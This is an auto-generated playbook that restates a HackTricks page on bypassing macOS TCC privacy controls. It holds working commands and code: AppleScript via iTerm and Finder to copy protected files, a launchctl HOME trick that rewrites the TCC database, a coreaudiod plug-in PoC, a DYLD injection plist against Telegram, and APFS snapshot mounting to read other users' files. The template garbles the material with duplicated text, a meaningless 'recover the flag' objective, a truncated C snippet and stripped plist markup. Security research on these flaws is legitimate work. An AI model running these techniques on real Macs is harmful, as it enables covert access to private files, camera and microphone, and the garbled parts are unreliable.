# macOS TCC Bypasses

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-861C278DFB00C014`
> Repository: shishirsub10/hacktricks
> Original path: macos-hardening/macos-security-and-privilege-escalation/macos-security-protections/macos-tcc/macos-tcc-bypasses/README.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/macos-hardening/macos-security-and-privilege-escalation/macos-security-protections/macos-tcc/macos-tcc-bypasses/README.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Unknown
**Difficulty:** 

## Description

This is not a bypass, it's just how TCC works: It doesn't protect from writing. If Terminal doesn't have access to read the Desktop of a user it can still write into it: The extended attribute com.apple.macl is added to the new file to give the creators app access to read it.

## Concept

This is not a bypass, it's just how TCC works: It doesn't protect from writing. If Terminal doesn't have access to read the Desktop of a user it can still write into it: The extended attribute com.apple.macl is added to the new file to give the creators app access to read it.

## Objective

Reproduce the documented solution for macOS TCC Bypasses and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Write Bypass
- Over iTerm
- Over iTerm (command 2)
- Over Finder

## Tools

python, file

## Phases

### exploitation: Write Bypass

This is not a bypass, it's just how TCC works: It doesn't protect from writing. If Terminal doesn't have access to read the Desktop of a user it can still write into it: The extended attribute com.apple.macl is added to the new file to give the creators app access to read it.

Documented artifact:
username@hostname ~ % ls Desktop 
ls: Desktop: Operation not permitted
username@hostname ~ % echo asd > Desktop/lalala
username@hostname ~ % ls Desktop
ls: Desktop: Operation not permitted
username@hostname ~ % cat Desktop/lalala
asd

### analysis: Over iTerm

Terminal, who doesn't have FDA, can call iTerm, which has it, and use it to perform actions: {% code title="iterm.script" %}

Documented artifact:
tell application "iTerm"
    activate
    tell current window
        create tab with default profile
    end tell
    tell current session of current window
        write text "cp ~/Desktop/private.txt /tmp"
    end tell
end tell

### analysis: Over iTerm (command 2)

Terminal, who doesn't have FDA, can call iTerm, which has it, and use it to perform actions: {% code title="iterm.script" %}

```bash
osascript iterm.script
```

### analysis: Over Finder

Or if an App has access over Finder, it could a script such as this one:

Documented artifact:
set a_user to do shell script "logname"
tell application "Finder"
set desc to path to home folder
set copyFile to duplicate (item "private.txt" of folder "Desktop" of folder a_user of item "Users" of disk of home) to folder desc with replacing
set t to paragraphs of (do shell script "cat " & POSIX path of (copyFile as alias)) as text
end tell
do shell script "rm " & POSIX path of (copyFile as alias)

### analysis: CVE-2020–9934 - TCC

The userland tccd daemon what using the HOME env variable to access the TCC users database from: $HOME/Library/Application Support/com.apple.TCC/TCC.db According to this Stack Exchange post and because the TCC daemon is running via launchd within the current user’s domain, it's possible to control all environment variables passed to it.\ Thus, an attacker could set $HOME environment variable in launchctl to point to a controlled directory, restart the TCC daemon, and then directly modify the TCC

```bash
# reset database just in case (no cheating!)
$> tccutil reset All
# mimic TCC's directory structure from ~/Library
$> mkdir -p "/tmp/tccbypass/Library/Application Support/com.apple.TCC"
# cd into the new directory
$> cd "/tmp/tccbypass/Library/Application Support/com.apple.TCC/"
# set launchd $HOME to this temporary directory
$> launchctl setenv HOME /tmp/tccbypass
# restart the TCC daemon
$> launchctl stop com.apple.tccd && launchctl start com.apple.tccd
# print out contents of TCC database and then give Terminal access to Documents
$> sqlite3 TCC.db .dump
$> sqlite3 TCC.db "INSERT INTO access
                   VALUES('kTCCServiceSystemPolicyDocumentsFolder',
                   'com.apple.Terminal', 0, 1, 1,
X'fade0c000000003000000001000000060000000200000012636f6d2e6170706c652e5465726d696e616c000000000003',
                   NULL,
                   NULL,
                   'UNUSED',
                   NULL,
                   NULL,
                   1333333333333337);"
# list Documents directory without prompting the end user
$> ls ~/Documents
```

### analysis: **SQLITE\_AUTO\_TRACE**

If the environment variable SQLITE_AUTO_TRACE is set, the library libsqlite3.dylib will start logging all the SQL queries. Many applications used this library, so it was possible to log all their SQLite queries. Several Apple applications used this library to access TCC protected information.

```bash
# Set this env variable everywhere
launchctl setenv SQLITE_AUTO_TRACE 1
```

### analysis: CVE-2020-29621 - Coreaudiod

The binary /usr/sbin/coreaudiod had the entitlements com.apple.security.cs.disable-library-validation and com.apple.private.tcc.manager. The first allowing code injection and second one giving it access to manage TCC. This binary allowed to load third party plug-ins from the folder /Library/Audio/Plug-Ins/HAL. Therefore, it was possible to load a plugin and abuse the TCC permissions with this PoC: For more info check the original report.

Documented artifact:
#import 
#import 

extern void TCCAccessSetForBundleIdAndCodeRequirement(CFStringRef TCCAccessCheckType, CFStringRef bundleID, CFDataRef requirement, CFBooleanRef giveAccess);

void add_tcc_entry() {
    CFStringRef TCCAccessCheckType = CFSTR("kTCCServiceSystemPolicyAllFiles");
    
    CFStringRef bundleID = CFSTR("com.apple.Terminal");
    CFStringRef pureReq = CFSTR("identifier \"com.apple.Terminal\" and anchor apple");
    SecRequirementRef requirement = NULL;
    SecRequirementCreateWithString(pureReq, kSecCSDefaultFlags, &requirement);
    CFDataRef requirementData = NULL;
    SecRequirementCopyData(requirement, kSecCSDefaultFlags, &requirementData);
    
    TCCAccessSetForBundleIdAndCodeRequirement(TCCAccessCheckType, bundleID, requirementData, kCFBooleanTrue);
}

__attribute__((constructor)) static void constructor(int argc, const char **argv) {
    
    add_tcc_entry();
    
    NSLog(@"[+] Exploitation finished...");
    exit(0);

### analysis: Firefox

The Firefox application had the com.apple.security.cs.disable-library-validation and com.apple.security.cs.allow-dyld-environment-variables entitlements: Fore more info about how to easily exploit this check the original report.

Documented artifact:
codesign -d --entitlements :- /Applications/Firefox.app
Executable=/Applications/Firefox.app/Contents/MacOS/firefox

    com.apple.security.cs.allow-unsigned-executable-memory
    
    com.apple.security.cs.disable-library-validation
    
    com.apple.security.cs.allow-dyld-environment-variables
    
    com.apple.security.device.audio-input
    
    com.apple.security.device.camera
    
    com.apple.security.personal-information.location
    
    com.apple.security.smartcard

### analysis: CVE-2023-26818 - Telegram

Telegram had the entitlements com.apple.security.cs.allow-dyld-environment-variables and com.apple.security.cs.disable-library-validation, so it was possible to abuse it to get access to its permissions such recording with the camera. You can find the payload in the writeup. Note how to use the env variable to load a library a custom plist was created to inject this library and launchctl was used to launch it:

Documented artifact:

       Label
        com.telegram.launcher
        RunAtLoad
        
        EnvironmentVariables
        
          DYLD_INSERT_LIBRARIES
          /tmp/telegram.dylib
        
        ProgramArguments
        
  /Applications/Telegram.app/Contents/MacOS/Telegram
        
        StandardOutPath
        /tmp/telegram.log
        StandardErrorPath
        /tmp/telegram.log

### analysis: CVE-2023-26818 - Telegram (command 2)

Telegram had the entitlements com.apple.security.cs.allow-dyld-environment-variables and com.apple.security.cs.disable-library-validation, so it was possible to abuse it to get access to its permissions such recording with the camera. You can find the payload in the writeup. Note how to use the env variable to load a library a custom plist was created to inject this library and launchctl was used to launch it:

```bash
launchctl load com.telegram.launcher.plist
```

### analysis: Terminal Scripts

It's quiet common to give terminal Full Disk Access (FDA), at least in computers used by tech people. And it's possible to invoke .terminal scripts using with it. .terminal scripts are plist files such as this one with the command to execute in the CommandString key: An application could write a terminal script in a location such as /tmp and launch it with a come such as:

Documented artifact:

 

    CommandString
    cp ~/Desktop/private.txt /tmp/;
    ProfileCurrentVersion
    2.0600000000000001
    RunCommandAsShell
    
    name
    exploit
    type
    Window Settings

**Expected:** // Write plist in /tmp/tcc.terminal
[...]
NSTask *task = [[NSTask alloc] init];
NSString * exploit_location = @"/tmp/tcc.terminal";
task.launchPath = @"/usr/bin/open";
task.arguments = @[@"-a", @"/System/Applications/Utilities/Terminal.app",
exploit_location]; task.standardOutput = pipe;
[task launch];

### privilege_escalation: CVE-2020-9771 - mount\_apfs TCC bypass and privilege escalation

Any user (even unprivileged ones) can create and mount a time machine snapshot an access ALL the files of that snapshot.\ The only privileged needed is for the application used (like Terminal) to have Full Disk Access (FDA) access (kTCCServiceSystemPolicyAllfiles) which need to be granted by an admin. {% code overflow="wrap" %} A more detailed explanation can be found in the original report.

```bash
# Create snapshot
tmutil localsnapshot

# List snapshots
tmutil listlocalsnapshots /
Snapshots for disk /:
com.apple.TimeMachine.2023-05-29-001751.local

# Generate folder to mount it
cd /tmp # I didn it from this folder
mkdir /tmp/snap

# Mount it, "noowners" will mount the folder so the current user can access everything
/sbin/mount_apfs -o noowners -s com.apple.TimeMachine.2023-05-29-001751.local /System/Volumes/Data /tmp/snap

# Access it
ls /tmp/snap/Users/admin_user # This will work
```

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `macos-hardening/macos-security-and-privilege-escalation/macos-security-protections/macos-tcc/macos-tcc-bypasses/README.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/macos-hardening/macos-security-and-privilege-escalation/macos-security-protections/macos-tcc/macos-tcc-bypasses/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
